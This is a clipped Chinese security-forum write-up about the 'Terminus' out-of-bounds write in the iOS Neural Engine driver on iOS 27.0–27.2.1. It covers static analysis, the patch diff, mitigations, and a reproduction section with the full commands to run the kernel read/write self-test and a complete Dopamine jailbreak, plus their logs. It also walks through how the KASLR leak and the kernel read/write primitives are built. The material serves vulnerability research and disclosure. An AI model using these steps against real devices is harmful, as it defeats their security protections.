---
title: 【看雪】利用Terminus 漏洞实现 iOS 27.0-27.2.1 越狱
source: https://bbs.kanxue.com/thread-294084.htm
source_host: bbs.kanxue.com
clip_date: 2026-12-30T00:23:47+08:00
trace_id: ae5c89f7-92f2-4069-91a1-d478976d3c1a
content_hash: 3b339beb46d7f6759a83270c14ef8ea62293aaf68d8320d14826576ac9de4277
status: synced
tags:
  - 看雪
series: null
feed_source: 看雪·二进制漏洞
ai_summary: null
ai_summary_style: null
images_status:
  total: 4
  succeeded: 4
  failed_urls: []
notion_page_id: 44575244-d011-8137-a13e-db63548b6c9a
ioc:
  cves: []
  cwes: []
  hashes:
    - 61919aab01dd5c3fa9e49fb1c244ba743637b25ea74cd37899f4922e0096541a
    - 769c71d4df1efa7e3b565f8116a14ec3e1b9ebedac659509b0db83276d7225b6
    - 8a112a1fd0823578766e5367139d5c363a4d8782a672f1c7407b4a8e4a52d5b5
    - 992ae39f2819472084a7070db8b8d081927238a1202c225a0afd9e9f8496e059
  domains: []
  tools: []
  techniques: []
---

> **项目说明**：本项目仅作为 iPhone 11 Pro Max（ `iPhone12,5` ）在 iOS 27.2（ `24B119` ）上完整越狱测试成功的演示记录，后续不再维护该项目。建议等待官方（Dopamine / Terminus 等上游项目）发布新版后再使用。
> 
> **AI 辅助说明**：本文的分析、代码整合与真机验证过程使用了 DeepSeek 与 OpenCode 作为辅助工具；主要提示词和操作过程见文末附录。

**真机测试成功截图（iPhone 11 Pro Max，iOS 27.2 / 24B119）：**

| 系统版本与机型 | Dopamine 已越狱 |
| --- | --- |
| ![iPhone 11 Pro Max iOS 27.2](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/854f334034255ead.png) | ![Dopamine 已越狱](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/c721c1d16354e3a6.png) |

| 主屏幕与常用应用 | Sileo 正常运行 |
| --- | --- |
| ![iPhone 主屏幕](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/0080a2d8b0187592.png) | ![Sileo 正常运行](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/1b304d1bd5e1fa27.png) |

> 目标设备：iPhone 11 Pro Max（ `iPhone12,5` ）  
> 系统版本：iOS 27.2（ `24B119` ）  
> 分析样本： `iPhone12,3,iPhone12,5_27.2_24B119_Restore.ipsw`  
> 分析工具： `ipsw` 、IDA Pro 9.5、Xcode 27.2、 `devicectl`  
> 利用基础：Terminus（ANE 内核读写）、momentarius（SPTM/TXM bypass）、Dopamine 3.x

* * *

## 一、漏洞信息

### 1\. 漏洞简述

-   **漏洞名称**：Apple Neural Engine HWX `PlanarMap` plane ID 越界写漏洞（Terminus）
-   **漏洞编号**：截至本文写作时暂无公开 CVE 编号
-   **漏洞类型**：边界校验缺失导致的栈上越界写 / 越界加法（32 位索引越界，成对使用可形成 64 位写入）
-   **漏洞影响**：内核信息泄露、内核任意读写、内核提权，并可进一步实现完整越狱
-   **CVSS 评分**：暂无官方 CVSS 评分，本文不自行评分
-   **利用难度**：高
-   **基础权限**：不需要；普通沙箱应用即可通过 ANE 模型加载路径触发

该漏洞位于 iOS 的 ANE 宿主驱动 `com.apple.driver.AppleH11ANEInterface` 中。HWX 模型里的 `PlanarMap` 记录通过属性 `0x581` 提供 plane ID，解析器将该值直接保存到描述符对象 `+0x84` ，却没有检查 plane ID 是否位于正常范围 `0..3` 。在后续绑定解析阶段， `populateBindIO` 直接以该 plane ID 乘以 4 索引栈上的 4 项 `uint32_t` 数组，造成栈内相邻局部变量的越界读写。

Terminus 利用这一缺陷构造 zero / unsigned-max / exact 写原语，并通过重定向 `host_statistics64` 缓存获得内核读原语；在取得内核读写后，将其接入 Dopamine 的越狱流程，最终在 iPhone 11 Pro Max、iOS 27.2 `24B119` 上完成从内核利用到完整越狱的闭环。

### 2\. 组件概述

**Apple Neural Engine（ANE）** 是 Apple SoC 中的专用神经网络加速单元。应用通过 ANE 相关框架提交模型和计算图；用户态无法直接访问 ANE 内部解析器，但可以通过加载 HWX 格式模型，使宿主驱动 `AppleH11ANEInterface` 对模型进行反序列化、绑定和图执行。

`AppleH11ANEInterface` 中与该漏洞相关的关键组件包括：

-   `ZinRtDeserializeUtil::HandleOperationCommand(...)` ：反序列化 HWX 命令流，负责处理 `PlanarMap` 的属性表；
-   `RtRuntimePlanarMapOperationDescriptionPrivate` ：运行时描述符，其中 `+0x84` 字段保存 plane ID；
-   `populateBindIO` ：根据 `PlanarMap` 绑定关系把 assignment / additive 字段写入解析器结果对象；
-   `populateAllIOBinds` 、 `traverseAllProcedureAndOperationGraphs` ：从顶层图遍历到绑定解析的调用链。

HWX 模型文件头为 `0xbeefface` ，内部包含 Mach-O 风格的 runtime section、符号表和重定位表。Terminus 使用的模板文件（如 `zero_h12_template.hwx` 、 `read_h12_template.hwx` ）中包含 `PlanarMap` 记录，可直接观察到超出正常范围的 plane ID，例如 `105/106` 、 `235/236` 、 `251/252` 等。

### 3\. 漏洞利用

完整利用过程可概括为以下几步：

1.  **恢复 KASLR slide**：构造截断的 LZFSE `bvxn` 流，通过 `com.apple.decmpfs` 让压缩文件读取返回未初始化的 VM free-list 页；进行内核栈 groom 后扫描泄露页中的帧链，用精确 kernelcache 中的返回地址候选投票得到 KASLR slide。
2.  **触发 ANE 越界写**：构造带非法 plane ID 的 HWX `PlanarMap` ，通过 `HandleOperationCommand` 将 plane ID 写入描述符 `+0x84` ；进入 `populateBindIO` 后，以该 plane ID 索引栈上 4 项数组，覆盖相邻局部变量。
3.  **构造内核写原语**：将两个相邻 plane 的 32 位 assignment 拼成 64 位写入，配合模板中的 additive 字段，形成 zero / max / exact 写。
4.  **构造内核读原语**：重定向 `host_statistics64(HOST_VM_INFO64)` 的缓存数据路径，将目标内核地址内容搬运回用户态。
5.  **持久化 socket KRW**：在初始化阶段用 ANE 完成一次性的页表、物理 aperture、socket 对象查找与伪造 mbuf 安装，随后停止 ANE，后续读写只通过 Unix socket 完成。
6.  **接入完整越狱链**：使用 momentarius 完成 SPTM/TXM 绕过与物理读写，再把 physrw 接入 Dopamine，完成提权、bootstrap、TrustCache、launchd hook、fakelib、Sileo 修复与用户态重启后的持久化。

### 4\. 漏洞影响

-   **影响系统版本**：iOS 27.0–27.2.1。
-   **修复版本**：Apple 在 iOS 27.3 beta 1（ `24C5037i` ）中修复；本地对比使用 27.3 构建 `24C69` 进一步确认修复点。
-   **受影响组件**： `com.apple.driver.AppleH11ANEInterface` ，iOS 27.2 `24B119` 中版本为 `10.102.4` 。
-   **硬件范围**：Terminus 在运行时根据精确 kernelcache、live kernel objects 和 ANE subtype 推导布局，不依赖静态 device profile；未知或歧义布局会在加载第一个模型前失败。本文完整越狱链的真机验证环境为 `iPhone12,5` 、27.2 `24B119` 。
-   **不受影响版本**：Terminus 项目说明中明确指出 iOS 26.x 与 iOS 18.x 不存在该问题。

### 5\. 解决方案

Apple 已在 iOS 27.3 beta 1（ `24C5037i` ）中修复该问题，建议升级到该版本或更高版本。

修复点在 `HandleOperationCommand` 对属性 `0x581` 的处理：在把 plane ID 写入描述符 `+0x84` 之前增加上界检查，拒绝 `plane_value >= 4` 的输入并返回错误状态。27.3 `24C69` 中新增的指令序列对应为：

```
LSR     X8, X23, #0x22          ; 高 32 位 value >> 2，即 plane_value / 4
CBNZ    X8, loc_out_of_range    ; plane_value >= 4 时进入报错路径
STR     W22, [X26,#0x84]        ; 仅在 0..3 范围内写入
```

报错路径会输出 `"%s: plane id %u out of range"` 并返回状态 `2` 。

在无法立即升级的设备上，可采取的缓解措施包括：

-   不加载来源不明的 ANE/HWX 模型文件；
-   对应用容器中的 `.hwx` 文件、ANE 模型加载行为进行审计；
-   在受管设备上限制不可信应用使用 ANE 私有接口或加载自定义模型；
-   对安全敏感环境优先升级到已修复的 iOS 版本。

* * *

## 二、漏洞复现

### 1\. 环境搭建

#### 靶机环境

| 项目  | 配置  |
| --- | --- |
| 设备  | iPhone 11 Pro Max（ `iPhone12,5` ） |
| 系统  | iOS 27.2（ `24B119` ） |
| 内核  | `Darwin Kernel Version 27.2.0 ... root:xnu-13432.42.3~28/RELEASE_ARM64_T8030` |
| CPU | arm64e |
| Developer Mode | 开启  |
| 设备状态 | 已配对、解锁并处于前台；Terminus 的 KASLR/ANE 阶段对前台状态敏感 |

为复现完整越狱链路，需要准备：

-   与设备精确匹配的 `kernelcache` ： `kernelcache.release.iphone12` ；
-   与当前系统对应的 SPTM/TXM 镜像： `sptm.t8030.release.im4p` 、 `txm.iphoneos.release.im4p` ；
-   已集成 Terminus 与 momentarius 的 Dopamine 工程。

> 说明：实际复现时可不暴露个人设备 UDID，文中以 `<UDID>` 表示。

#### 攻击/构建环境

-   macOS + Xcode 27.2（iOS 27.2 SDK）
-   `devicectl`
-   Terminus / Dopamine 源码仓库
-   `ipsw` 、IDA Pro 9.5（用于样本解包与静态分析）
-   可选：Terminus Demo（用于单独验证 KASLR 与 KRW 原语）

#### 样本准备

从 IPSW 中提取所需组件：

```bash
unzip "iPhone12,3,iPhone12,5_27.2_24B119_Restore.ipsw" \
  BuildManifest.plist \
  kernelcache.release.iphone12 \
  Firmware/ane/h12_ane_fw_metis.im4p

ipsw kernel dec kernelcache.release.iphone12 -o kernelcache.macho
ipsw img4 im4p extract Firmware/ane/h12_ane_fw_metis.im4p \
  -o h12_ane_fw_metis.payload
ipsw kernel extract kernelcache.macho/kernelcache.release.iphone12.decompressed \
  com.apple.driver.AppleH11ANEInterface -o kexts
```

关键样本校验信息：

| 文件  | 说明  | SHA-256 |
| --- | --- | --- |
| `kernelcache.release.iphone12` | 原始 IMG4/LZFSE，20.9 MiB | `769c71d4df1efa7e3b565f8116a14ec3e1b9ebedac659509b0db83276d7225b6` |
| `kernelcache.release.iphone12.decompressed` | 解压后 arm64e 文件集，67,862,528 B | `8a112a1fd0823578766e5367139d5c363a4d8782a672f1c7407b4a8e4a52d5b5` |
| `com.apple.driver.AppleH11ANEInterface` | ANE 宿主驱动 KEXT，1,926,264 B | `61919aab01dd5c3fa9e49fb1c244ba743637b25ea74cd37899f4922e0096541a` |
| `h12_ane_fw_metis.payload` | ANE 侧固件，4.5 MiB | `992ae39f2819472084a7070db8b8d081927238a1202c225a0afd9e9f8496e059` |

### 2\. 复现过程

#### 步骤一：单独复现 Terminus KRW（可选但推荐）

Terminus Demo 提供 `--krw-self-test` ，可用于在不进入完整 Dopamine 越狱流程的情况下验证漏洞利用核心：

```bash
xcrun devicectl device process launch --device <UDID> --console \
  --terminate-existing com.forcequit.demo -- --krw-self-test
```

冷启动时可观察到 KASLR 泄露、目标布局推导、ANE transport 和持久化 socket carrier 安装：

```yaml
[*] iOS 27.2 (24B119), uid 501
[*] kernel layout derived from the exact kernelcache
com.apple.kernel 080AA3DC-3398-33F9-BAAB-F900BF0D4D6C (kern.uuid),
715022 candidate return addresses
[1] LZFSE stream: one "bvxn" block for 698 bytes, last 22 bytes dropped -> 42 bytes
[*] memory: 3748 MB RAM, 2008 MB available to this app before jetsam
[*] squeeze: 1616 MB held, 384 MB target headroom, 390 MB available
[*] groom: 0.99s: 800 stacks parked for 15 ms, 1616 MB held
   6.9s  31863 reads  120707 pages  9 with a frame chain
          best 0x37bb8000, 37 votes to 9  (2 ticks, 2 parks)
[+] KASLR slide          0x37bb8000
    kernel load address  0xfffffff03ebc4000 (com.apple.kernel)
[Terminus] KRW target derived: ANE subtype 3 (iPhone12,5/24B119)
[Terminus] KRW model templates verified
[Terminus] KRW ANE transport ready
[Terminus] KRW persistent carrier state ready
[Terminus] KRW carrier selected: socket
[Terminus] KRW ready: slide=0x0000000037bb8000 base=0xfffffff03ebc4000
```

自测确认：

-   `krw_init()` 返回成功；
-   持久化 socket carrier 生效；
-   可从 `info.kernelBase` 读取到 `MH_MAGIC_64` （ `0xfeedfacf` ）；
-   `krw_deinit()` 可以恢复 socket queue 并正常退出。

#### 步骤二：构建并安装 Dopamine

将 Terminus 集成到 Dopamine 后，构建 BaseBin 和 App，并安装到真机：

```bash
DEVELOPER_DIR=/Applications/Xcode.app/Contents/Developer \
xcodebuild -project Application/Dopamine.xcodeproj -scheme Dopamine \
  -configuration Debug -sdk iphoneos \
  -destination 'generic/platform=iOS' \
  -derivedDataPath <DerivedData> \
  DEVELOPMENT_TEAM=<TEAM_ID> CODE_SIGN_STYLE=Automatic \
  -allowProvisioningUpdates build

xcrun devicectl device install app --device <UDID> <Dopamine.app>
```

将 kernelcache、SPTM、TXM 放入应用容器 `Documents` ：

```bash
xcrun devicectl device copy to --device <UDID> \
  --source /path/to/kernelcache.release.iphone12 \
  --destination Documents/kernelcache \
  --domain-type appDataContainer --domain-identifier com.opa334.Dopamine

xcrun devicectl device copy to --device <UDID> \
  --source /path/to/sptm.t8030.release.im4p \
  --destination Documents/sptm.img4 \
  --domain-type appDataContainer --domain-identifier com.opa334.Dopamine

xcrun devicectl device copy to --device <UDID> \
  --source /path/to/txm.iphoneos.release.im4p \
  --destination Documents/txm.img4 \
  --domain-type appDataContainer --domain-identifier com.opa334.Dopamine
```

> 注意：设备需保持解锁并处于前台；在测试进程中若提前执行 exploit，iOS launch watchdog 可能在约 50 秒后终止进程。进程退出时 Terminus 的 socket carrier 若尚未清理，会触发二次 `sbflush` panic。因此复现时应使用正常 UI 启动后的后台线程执行越狱流程。

#### 步骤三：冷启动运行完整越狱

冷启动后确认设备处于未越狱状态：

```
[state] jailbroken=0 version=(null) bootstrapped=0 root=(null) jbroot=0
```

运行完整越狱 + finalize（用户态重启）：

```bash
xcrun devicectl device process launch --device <UDID> --console \
  --terminate-existing com.opa334.Dopamine -- terminus-jb-selftest finalize
```

关键日志如下（来自最终验证构建）：

```yaml
[jbselftest] supported=1
[jbselftest] gather=ok
[+] KASLR slide          0x44d7c000
[Terminus] KRW target derived: ANE subtype 3 (iPhone12,5/24B119)
[Terminus] KRW model templates verified
[Terminus] KRW ANE transport ready
[Terminus] KRW persistent carrier state ready
[Terminus] KRW carrier selected: socket
[Terminus] KRW ready: slide=0x0000000044d7c000 base=0xfffffff04bd88000
[momentarius] target_pte: 0x4600008825a8603
[momentarius] PTE LANDED after 7609 ms
[jbselftest] exploit=ok
[jbselftest] physrw=ok
[momentarius] physical writes: 20 verified, 0 repeated, 0 PTE edits repeated, 8 of 24 windows used
[jbselftest] cleanup=ok
[jbselftest] elevate=ok uid=0 gid=0
[jbselftest] /var access=ok
[jbselftest] showNonDefault=ok
[jbselftest] devmode=ok
[jbselftest] jailbreakRoot=ok
[jbselftest] bootstrap=ok
[jbselftest] bootlogo=ok
[jbselftest] trustcache=ok
[jbselftest] launchdhook=ok
[jbselftest] protection=ok
[jbselftest] fakelib=ok
[jbselftest] finalizeBootstrap=ok
[jbselftest] duplicateApps=ok
[jbselftest] cleanupPost=ok
[jbselftest] finalize=triggered
```

> 说明：KASLR slide 每个 boot 不同；上面的 `0x37bb8000` 与 `0x44d7c000` 分别来自不同 boot 的分析/验证记录。

#### 步骤四：验证用户态重启后的持久化

finalize 会触发用户态重启。等待设备重新连接后再次检查：

```
[state] jailbroken=1 version=3.0.13 bootstrapped=1
root=/private/preboot/.../procursus jbroot=1
```

此时：

-   `/var/jb` 有效；
-   Sileo 2.5.1 已注册并可启动；
-   `hookd` 等 BaseBin 组件运行；
-   Terminus KRW carrier 已清理，设备没有新的 panic。

* * *

## 三、漏洞分析

### 1\. 基本信息

| 项目  | 内容  |
| --- | --- |
| 漏洞文件 | `com.apple.driver.AppleH11ANEInterface` （磁盘文件名即该 bundle 名） |
| 漏洞模块版本 | iOS 27.2 `24B119` ： `10.102.4` |
| 模块 UUID | `1BA16C50-DADB-3D5F-93EA-5EEA7CDB2A5A` |
| 模块加载基址 | `0xfffffff007468c50` |
| 文件大小 | 1,926,264 B（ `0x1d6478` ） |
| `__TEXT_EXEC` | 文件偏移 `0x50000` ，虚拟地址 `0xfffffff008937e80` – `0xfffffff008a8fe80` |
| 漏洞函数 | `ZinRtDeserializeUtil::HandleOperationCommand` ，静态地址 `0xfffffff008a7b3f0` |
| 越界写入点 | 属性 `0x581` 分支 `0xfffffff008a7b944` ： `STR W22, [X26,#0x84]` |
| 消费函数 | `populateBindIO` ，静态地址 `0xfffffff00897c9d4` |
| 越界读写点 | `0xfffffff00897cb1c` （assignment）、 `0xfffffff00897cb48` （additive）、类型 5 路径 `0xfffffff00897cc80` 起 |
| 漏洞对象 | `PlanarMap` 运行时描述符 `+0x84` 的 plane ID 字段，以及 `populateBindIO` 的栈上临时数组 |

> 本文中所有函数地址均为未加 KASLR slide 的静态地址；运行时需加上当前 boot 的 slide。

### 2\. 背景知识

#### 2.1 ANE 与 HWX 模型

ANE 使用 HWX 文件描述计算图和算子。HWX 文件中包含 runtime section、符号表、重定位信息以及以 `PlanarMap` 为代表的运行时元数据。 `PlanarMap` 描述输入/输出平面（plane）与缓冲区之间的映射关系。

在 Terminus 使用的 HWX 模板中，一个 `PlanarMap` 记录的关键字段布局为：

-   `+0x04` ： `sizeWords` ；
-   `+0x24` ：opcode，必须为 `4` ；
-   `+0x34` ：mapType，family 为 `6/7/8` ；
-   `+0x58` ：prefix symbol（带重定位）；
-   `+0x64` ：plane ID；
-   `+0x9c` ：assignment 字段；
-   `+0xb8` ：additive 字段；
-   `+0xd8` ：group symbol（带重定位）。

正常情况下 plane ID 只应该是 `0..3` ，对应最多 4 个输入/输出平面。

#### 2.2 属性 0x581 与反序列化

`HandleOperationCommand` 处理 HWX 命令流。迭代器每次读取一对 `(command, value)` ：

-   低 32 位作为命令 ID（寄存器 `W23` ）；
-   高 32 位作为值（寄存器 `W22` ）。

属性 `0x581` 专用于设置 `PlanarMap` 的 plane ID。解析器只检查对象/运行模式标志 `W19` ，随后把 `W22` 直接写入描述符 `+0x84` ，没有做 `0..3` 范围检查。

#### 2.3 populateBindIO 中的栈数组

`populateAllIOBinds` 在栈上准备一个 0x80 字节的结果对象（ `SP + 0x2A0 + var_1D0` ）。在绑定类型 4/5 路径中， `populateBindIO` 将其中的两块 4 项 `uint32_t` 数组作为临时表：

-   数组 A（additive 表）：基址 `X12 = X20 + 0x1C` ；
-   数组 B（assignment 表）：基址 `X13 = X20 + 0x2C` 。

然后以 `node + 0x84` 的 plane ID 作为下标直接访问：

```c
// 语义化后的核心操作
*(uint32_t *)(X20 + 0x2C + 4 * plane) = assignment;  // 写入 assignment 低 32 位
*(uint32_t *)(X20 + 0x1C + 4 * plane) += additive;    // 加上 additive 低 32 位
```

正常 `plane ∈ [0, 3]` 时只访问两个 4 项数组；攻击者把 `plane` 设为更大的值时，访问会落到 `populateAllIOBinds` 栈帧中的其他局部变量。

### 3\. 详细分析

#### 1\. 基础分析

分析样本为 `iPhone12,3,iPhone12,5_27.2_24B119_Restore.ipsw` 中的 `kernelcache.release.iphone12` 。解压后的 kernelcache 是 67,862,528 字节的 arm64e FILESET Mach-O，包含 256 条加载命令； `LC_FILESET_ENTRY` 中可找到 `com.apple.kernel` 与 `com.apple.driver.AppleH11ANEInterface` 。

在 IDA 中直接载入完整 kernelcache 时，KExt 正文并不在完整映射中；需要从 fileset 条目中单独提取 `com.apple.driver.AppleH11ANEInterface` ：

-   fileset 条目 #082；
-   文件偏移 `0x464c50` ；
-   提取大小 `0x1d6478` ；
-   加载地址 `0xfffffff007468c50` ；
-   5,296 个无符号函数。

通过字符串 `populateBindIO` 、 `populateAllIOBinds` 、 `traverseAllProcedureAndOperationGraphs` 的交叉引用，以及属性 `0x581` 的立即数搜索，可以定位到完整调用链与漏洞写入点。

关键样本信息：

| 项目  | 值   |
| --- | --- |
| 27.2 `24B119` kernelcache SHA-256 | `769c71d4...6d7225b6` |
| 27.2 解压后 kernelcache SHA-256 | `8a112a1f...a52d5b5` |
| 27.2 `com.apple.driver.AppleH11ANEInterface` SHA-256 | `61919aab...96541a` |
| 27.2 KEXT UUID | `1BA16C50-DADB-3D5F-93EA-5EEA7CDB2A5A` |
| 27.2 KEXT 版本 | `10.102.4` |
| 运行时 ANE subtype | `3` （H12 系列） |
| Terminus read sink plane | `235 / 236` |
| Terminus write plane | `91 / 92` |
| Terminus scratch | 静态 `0xfffffff00adad000` ，大小 `0x3000` |

#### 2\. 静态分析

##### 1\. 函数调用链

主要调用链如下：

```
traverseAllProcedureAndOperationGraphs  0xfffffff008964394
        └── populateAllIOBinds           0xfffffff00897b550
                ├── populateBindIO       0xfffffff00897c9d4   (类型 4/5 绑定路径)
                └── ...
```

平面 ID 的生成与消费链路：

```
HWX 模型命令流
    ↓
ZinRtDeserializeUtil::HandleOperationCommand   0xfffffff008a7b3f0
    ├── 读取命令 / 值：W23 = 0x581, W22 = plane_id
    ├── CMP W23, #0x581
    └── STR W22, [X26, #0x84]                  0xfffffff008a7b944
                ↓
populateBindIO                                 0xfffffff00897c9d4
    ├── LDR W16, [X1, #0x84]                   0xfffffff00897cb00
    ├── LSL X16, X16, #2
    ├── 访问 X20 + 0x1C / X20 + 0x2C + 4*plane
    └── STR W2, [X3] / STR W1, [X2]
```

`HandleOperationCommand` 中与属性 `0x581` 相关的关键汇编：

```
; 0xfffffff008a7b7f0: 属性 0x581 分支
CMP     W23, #0x581
B.EQ    loc_FFFFFFF008A7B940
CMP     W23, #0x582
B.NE    def_FFFFFFF008A7B6A8

; 0xfffffff008a7b940: 属性 0x581 处理
CBZ     W19, loc_FFFFFFF008A7C088
STR     W22, [X26,#0x84]     ; plane ID 写入描述符对象 +0x84
B       def_FFFFFFF008A7B6A8
```

`populateBindIO` 中的无界索引逻辑：

```dockerfile
; 0xfffffff00897caf4 .. 0xfffffff00897cb48
LDR     X1,  [X0,X17,LSL#3]       ; node
LDR     X16, [X1,#0x98]           ; 描述符数据指针
LDR     X2,  [X16,#0x28]          ; 32 位 assignment 值
LDR     W16, [X1,#0x84]           ; plane ID（来自属性 0x581）
LSL     X16, X16, #2
CMP     X16, W16,SXTW             ; 只检查 32->64 符号扩展，不检查 <=3
ADD     X3,  X13, W16,SXTW
...
STR     W2,  [X3]                 ; *(X20+0x2C+4*plane) = assignment

LDR     W16, [X1,#0x84]
LSL     X16, X16, #2
ADD     X2,  X12, W16,SXTW
...
LDR     W16, [X1,#0x90]           ; additive
LDR     W1,  [X2]
ADD     W1,  W1, W16
STR     W1,  [X2]                 ; *(X20+0x1C+4*plane) += additive
```

类型 5 路径（ `0xfffffff00897cc80..0xfffffff00897ccf0` ）重复同样模式，只是两张表的基址交换。

##### 2\. 补丁 Diff

Apple 在 iOS 27.3 beta 1（ `24C5037i` ）中修复该问题。本文进一步对比了 27.2 `24B119` 与 27.3 `24C69` 的 `AppleH11ANEInterface` ：

| 项目  | 27.2 `24B119` | 27.3 `24C69` |
| --- | --- | --- |
| 原始 kernelcache SHA-256 | `769c71d4...6d7225b6` | `b4329de8...37865a01` |
| 解压 kernelcache 大小 | 67,862,528 B | 68,124,672 B |
| `AppleH11ANEInterface` 大小 | 1,926,264 B | 2,057,744 B |
| kext 版本 / UUID | `10.102.4` / `1BA16C50-DADB-3D5F-93EA-5EEA7CDB2A5A` | `10.205.3` / `E30E40BA-6792-3C12-87E7-6926B4AC7A3A` |
| `__TEXT_EXEC` 基址 | `0xfffffff008937e80` | `0xfffffff008947bc0` |
| `HandleOperationCommand` | `0xfffffff008a7b3f0` | `0xfffffff008a6f460` |
| `populateBindIO` | `0xfffffff00897c9d4` | `0xfffffff00898e26c` |

27.2 中 `CMP W23, #0x581` 直接跳转到写入 `+0x84` 的分支；27.3 中同一属性分支（ `0xfffffff008a6f860` ）的跳转目标变成 `0xfffffff008a6f9b0` ，并新增：

```
; 27.3: 0xfffffff008a6f9b0
LSR     X8, X23, #0x22          ; 高 32 位 value >> 2，即 plane_value / 4
CBNZ    X8, loc_FFFFFFF008A7076C ; plane_value >= 4 进入报错路径
CBZ     W19, loc_FFFFFFF008A70384
STR     W22, [X26,#0x84]        ; 只有 0..3 才能写入描述符 +0x84
```

伪代码更直观：

```c
if ((_DWORD)v33 != 1409) { /* 1409 == 0x581 */ ... }
if (v33 >> 34 != 0) {      // 高 32 位 value >> 2 != 0 -> plane_value >= 4
    log_error("%s: plane id %u out of range", ...);
    return 2;
}
// 只有 plane_value < 4 才会执行下面的写入
```

补丁 diff 的核心结论：

-   **修复位于反序列化入口 `HandleOperationCommand`**：拒绝大于 3 的 plane ID；
-   **消费端 `populateBindIO` 没有增加边界检查**：27.2 与 27.3 中数组索引逻辑逐行一致，仍然直接信任 `node + 0x84` ；
-   因此若未来有其他路径可以绕过属性反序列化写入非法 plane ID， `populateBindIO` 的无界索引风险仍然存在。

##### 3\. 漏洞函数分析

###### HandleOperationCommand

-   职责：反序列化 HWX 命令流，将属性写入 `RtRuntimePlanarMapOperationDescriptionPrivate` 等描述符对象。
-   漏洞点：属性 `0x581` 直接写入 `[X26, #0x84]` ，缺少 `plane_id <= 3` 校验。
-   触发条件：构造一个合法的 HWX `PlanarMap` ，在命令流中设置属性 `0x581` 为任意大于 3 的 32 位值，并让该 map 参与后续绑定解析。

###### populateBindIO

-   职责：根据绑定类型为 `PlanarMap` 分配/更新 assignment 与 additive 字段。
-   漏洞点：将 `node + 0x84` 的 plane ID 直接作为 4 项数组的下标。
-   数据结构：
    -   数组 A： `X20 + 0x1C` ，4 项 `uint32_t` ，用于 `+= additive` ；
    -   数组 B： `X20 + 0x2C` ，4 项 `uint32_t` ，用于 `= assignment` 。
-   越界偏移关系（相对输出对象 `X20` ）：

| plane | 数组 A 偏移（ `+0x1C+4*plane` ） | 数组 B 偏移（ `+0x2C+4*plane` ） | 典型用途 |
| --- | --- | --- | --- |
| 91 / 92 | `+0x188` / `+0x18C` | `+0x198` / `+0x19C` | legacy write pair |
| 93 / 94 | `+0x190` / `+0x194` | `+0x1A0` / `+0x1A4` | redirect write pair |
| 103 / 104 | `+0x1B8` / `+0x1BC` | `+0x1C8` / `+0x1CC` | H18 redirect pair |
| 105 / 106 | `+0x1C0` / `+0x1C4` | `+0x1D0` / `+0x1D4` | zero pair |
| 235 / 236 | `+0x3C8` / `+0x3CC` | `+0x3D8` / `+0x3DC` | H12 read sink pair |
| 237 / 238 | `+0x3D0` / `+0x3D4` | `+0x3E0` / `+0x3E4` | H13 / redirect read sink pair |
| 251 / 252 | `+0x408` / `+0x40C` | `+0x418` / `+0x41C` | common group pair |

两个相邻 plane 会分别写入同一目标位置的相邻 32 位字，因此可以把模板中可 patch 的 assignment 低/高 32 位拼成一个 64 位值写入解析器栈帧，达到劫持后续解析流程的目的。

#### 3\. 动态分析

##### KASLR 泄露

Terminus 通过向 `com.apple.decmpfs` 注入截断的 LZFSE 流获取内核页信息：

1.  构造 magic `0x636d7066` 、type 11（内联 LZFSE）、 `uncompressed_size = 65536` 的 xattr；
2.  压缩 698 字节已知明文得到单个 `bvxn` 块，截掉末尾 22 字节，实际流长 42 字节；
3.  设置 `UF_COMPRESSED` ，共享 `mmap` 并 `msync(MS_INVALIDATE)` ；
4.  通过 `pread` 触发解压，解码器报告输出 65536 字节，但只有开头部分被初始化，剩余页面来自 VM free list；
5.  进行线程 park 和匿名内存 squeeze，制造 pageout / stack collection；
6.  扫描泄露页中的帧链，用保存的 `x30` 低 32 位对精确 kernelcache `__TEXT_EXEC` 中的返回地址候选投票；
7.  只有当最高票至少包含 12 个不同返回地址且为第二名两倍时，才发布 slide。

在 27.2 `24B119` 的分析运行中，候选返回地址数量为 715,022；一次冷启动投票结果为 `best 0x37bb8000, 37 votes to 9` ，因此得到：

```
KASLR slide        0x37bb8000
kernel load addr   0xfffffff03ebc4000  (com.apple.kernel)
```

而在 Dopamine 最终验证的另一轮 boot 中，恢复得到的 slide 为：

```
KASLR slide        0x44d7c000
KRW ready          slide=0x0000000044d7c000 base=0xfffffff04bd88000
```

二者不同，符合 KASLR 每个 boot 随机化的预期。

##### 从栈越界到内核读写原语

Terminus 的 ANE 原语细节如下：

1.  **模板选择**：根据运行时 ANE subtype 和推导几何选择模型模板。本次 `iPhone12,5 / 24B119` 上：
    -   ANE subtype： `3` ；
    -   read sink plane： `235 / 236` ；
    -   write plane： `91 / 92` ；
    -   使用 `zero_h12_template.hwx` 与 `read_h12_template.hwx` 。
2.  **zero 写**：计算 `encoded = address + 0x80` ，把低/高 32 位写入 zero 模板 `PlaneMap` 的 `+0x9c` 字段（文件偏移 `0x45f0` / `0x4724` ，对应 plane 105/106），触发 `populateBindIO` 的越界写，将后续解析流程引导到目标地址并写入 0。
3.  **max 写**：加载 `write_max_template.hwx` ，patch 目标 map 的 plane 为推导得到的 `91/92` ，patch `+0x9c` 为目标地址低/高 32 位，并把 value 字段低/高 32 位改为待写值。由于原语具有单调 max 语义，可写入 `UINT64_MAX` 或在目标旧值不超过新值时得到期望结果。
4.  **组合写 / exact 写**：先 zero 再 max 得到任意 64 位写；对需要避开 zero-max 窗口的目标，使用 `write_exact6_template.hwx` ，在 0x3000 字节 scratch 中伪造 context、procedure、descriptor、metadata、log vector 等对象，通过 type-9 helper 的 `[value, value+1)` 区间检查执行精确存储。
5.  **读原语**：连续调用 16 次 `host_statistics64(HOST_VM_INFO64)` 超过缓存请求计数上限，用 max 写冻结 `hostVMInfo64ControlBase` ；在 scratch 中伪造读取上下文，并 patch `read_h12_template.hwx` 的 4 个关键 map（plane `235/236/251/252` ）的 assignment 为目标 relay / context；加载模型后，越界写把目标值写入 `relay + 0x48` 与 `relay + 0x90` ，随后由 `host_statistics64(1)` 取回并解码：

```c
value = ((uint64_t)KRWRead32(relayAfter, 0x90) << 32) |
        KRWRead32(relayAfter, 0x48);
```

